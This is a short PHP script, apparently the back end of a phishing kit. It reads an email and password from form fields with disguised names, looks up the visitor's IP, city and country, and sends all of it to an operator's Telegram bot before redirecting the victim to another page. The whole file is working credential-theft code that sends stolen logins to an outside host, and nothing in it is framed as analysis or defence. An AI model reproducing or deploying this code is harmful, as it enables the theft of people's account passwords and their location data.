<?php
require 'config.php';

// Función para obtener país y ciudad desde la IP
function getGeoInfo($ip) {
    $response = @file_get_contents("http://ip-api.com/json/{$ip}?fields=country,city");
    if ($response) {
        $data = json_decode($response, true);
        return [
            'country' => $data['country'] ?? 'Desconocido',
            'city'    => $data['city'] ?? 'Desconocido'
        ];
    }
    return ['country' => 'Desconocido', 'city' => 'Desconocido'];
}

// Capturar datos del formulario
$email    = $_POST['papas'] ?? '';
$password = $_POST['verduras'] ?? '';
$ip       = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
$geo      = getGeoInfo($ip);

// Fecha y hora exacta
date_default_timezone_set('America/New_York'); // Cambia a tu zona horaria
$horaExacta = date("H:i");

// Crear mensaje
$mensaje = "📩 Nuevo registro:\n";
$mensaje .= "📧 Correo: {$email}\n";
$mensaje .= "🔑 Contraseña: {$password}\n";
$mensaje .= "🌍 IP: {$ip}\n";
$mensaje .= "🏙️ Ciudad: {$geo['city']}\n";
$mensaje .= "🇨🇴 País: {$geo['country']}\n";
$mensaje .= "🕒 Hora: {$horaExacta}";

// Enviar a Telegram
$url = "https://api.telegram.org/bot{$botToken}/sendMessage";
$params = [
    'chat_id' => $chatId,
    'text'    => $mensaje
];
file_get_contents($url . "?" . http_build_query($params));

// Redirigir
header("Location: pindex.html");
exit;
